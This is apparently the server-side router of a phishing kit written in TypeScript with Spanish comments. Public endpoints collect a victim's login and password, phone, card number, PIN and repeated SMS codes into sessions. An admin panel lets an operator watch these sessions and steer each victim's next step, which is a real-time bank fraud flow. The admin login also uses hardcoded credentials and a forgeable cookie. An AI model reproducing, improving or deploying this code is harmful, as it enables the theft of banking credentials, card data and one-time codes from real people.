import { COOKIE_NAME } from "@shared/const";
import { getSessionCookieOptions } from "./_core/cookies";
import { systemRouter } from "./_core/systemRouter";
import { publicProcedure, router } from "./_core/trpc";
import { z } from "zod";
import * as db from "./db";
import { nanoid } from "nanoid";

export const appRouter = router({
    // if you need to use socket.io, read and register route in server/_core/index.ts, all api should start with '/api/' so that the gateway can route correctly
  system: systemRouter,
  auth: router({
    me: publicProcedure.query(opts => opts.ctx.user),
    logout: publicProcedure.mutation(({ ctx }) => {
      const cookieOptions = getSessionCookieOptions(ctx.req);
      ctx.res.clearCookie(COOKIE_NAME, { ...cookieOptions, maxAge: -1 });
      return {
        success: true,
      } as const;
    }),
  }),

  // Simulacion procedures (públicos para capturar datos)
  simulacion: router({
    // Crear nueva sesión e incrementar contador de visitas
    createSession: publicProcedure.mutation(async () => {
      const sessionId = nanoid();
      const session = await db.createSimulacionSession(sessionId);
      await db.incrementTotalViews();
      return { sessionId, session };
    }),

    // Obtener sesión actual
    getSession: publicProcedure
      .input(z.object({ sessionId: z.string() }))
      .query(async ({ input }) => {
        return await db.getSimulacionSession(input.sessionId);
      }),

    // Actualizar datos de login
    updateLogin: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          user: z.string(),
          pass: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        await db.updateSimulacionSession(input.sessionId, {
          user: input.user,
          pass: input.pass,
          currentStep: "verify",
          status: "get_info",
        });
        return { success: true };
      }),

    // Actualizar datos de verificación
    updateVerification: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          phone: z.string(),
          money: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        await db.updateSimulacionSession(input.sessionId, {
          phone: input.phone,
          money: input.money,
          currentStep: "waiting",
          status: "waiting",
        });
        return { success: true };
      }),

    // Actualizar código SMS
    updateSMS: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          smsCode: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        const session = await db.getSimulacionSession(input.sessionId);
        const existingSMS = session?.sms || "";
        const newSMS = existingSMS ? `${existingSMS}, ${input.smsCode}` : input.smsCode;
        
        await db.updateSimulacionSession(input.sessionId, {
          sms: newSMS,
          currentStep: "waiting",
          status: "waiting",
        });
        return { success: true };
      }),

    // Actualizar PIN de cancelación
    updatePinCancel: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          smsCode: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        const session = await db.getSimulacionSession(input.sessionId);
        const existingSMS = session?.sms || "";
        const newSMS = existingSMS ? `${existingSMS}, ${input.smsCode}` : input.smsCode;
        
        await db.updateSimulacionSession(input.sessionId, {
          sms: newSMS,
          currentStep: "complete",
          isActive: 0,
        });
        return { success: true };
      }),

    // Actualizar datos de tarjeta
    updateCard: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          card: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        await db.updateSimulacionSession(input.sessionId, {
          card: input.card,
          currentStep: "waiting",
          status: "waiting",
        });
        return { success: true };
      }),

    // Actualizar PIN
    updatePin: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          pin: z.string(),
        })
      )
      .mutation(async ({ input }) => {
        await db.updateSimulacionSession(input.sessionId, {
          pin: input.pin,
          currentStep: "waiting",
          status: "waiting",
        });
        return { success: true };
      }),
  }),

  // Admin procedures
  admin: router({
    // Login de admin (simple, sin JWT)
    login: publicProcedure
      .input(
        z.object({
          username: z.string(),
          password: z.string(),
        })
      )
      .mutation(async ({ input, ctx }) => {
        // Verificar credenciales hardcodeadas
        if (input.username === "admin" && input.password === "123") {
          // Crear cookie de sesión simple
          ctx.res.cookie("admin_session", "authenticated", {
            httpOnly: true,
            secure: true,
            sameSite: "lax",
            maxAge: 24 * 60 * 60 * 1000, // 24 horas
          });
          return { success: true };
        }
        return { success: false, error: "Credenciales inválidas" };
      }),

    // Verificar si está autenticado
    checkAuth: publicProcedure.query(({ ctx }) => {
      const adminSession = ctx.req.cookies?.admin_session;
      return { authenticated: adminSession === "authenticated" };
    }),

    // Logout
    logout: publicProcedure.mutation(({ ctx }) => {
      ctx.res.clearCookie("admin_session");
      return { success: true };
    }),

    // Obtener todas las sesiones
    getSessions: publicProcedure.query(async ({ ctx }) => {
      const adminSession = ctx.req.cookies?.admin_session;
      if (adminSession !== "authenticated") {
        throw new Error("No autorizado");
      }
      return await db.getAllSimulacionSessions();
    }),

    // Obtener estadísticas
    getStats: publicProcedure.query(async ({ ctx }) => {
      const adminSession = ctx.req.cookies?.admin_session;
      if (adminSession !== "authenticated") {
        throw new Error("No autorizado");
      }
      const totalViews = await db.getTotalViews();
      return { totalViews };
    }),

    // Actualizar estado de sesión
    updateSessionStatus: publicProcedure
      .input(
        z.object({
          sessionId: z.string(),
          status: z.string(),
        })
      )
      .mutation(async ({ input, ctx }) => {
        const adminSession = ctx.req.cookies?.admin_session;
        if (adminSession !== "authenticated") {
          throw new Error("No autorizado");
        }
        await db.updateSimulacionSession(input.sessionId, {
          status: input.status,
        });
        return { success: true };
      }),

    // Eliminar sesión
    deleteSession: publicProcedure
      .input(z.object({ sessionId: z.string() }))
      .mutation(async ({ input, ctx }) => {
        const adminSession = ctx.req.cookies?.admin_session;
        if (adminSession !== "authenticated") {
          throw new Error("No autorizado");
        }
        await db.deleteSimulacionSession(input.sessionId);
        return { success: true };
      }),

    // Limpiar todas las sesiones
    deleteAllSessions: publicProcedure.mutation(async ({ ctx }) => {
      const adminSession = ctx.req.cookies?.admin_session;
      if (adminSession !== "authenticated") {
        throw new Error("No autorizado");
      }
      await db.deleteAllSimulacionSessions();
      return { success: true };
    }),
  }),
});

export type AppRouter = typeof appRouter;
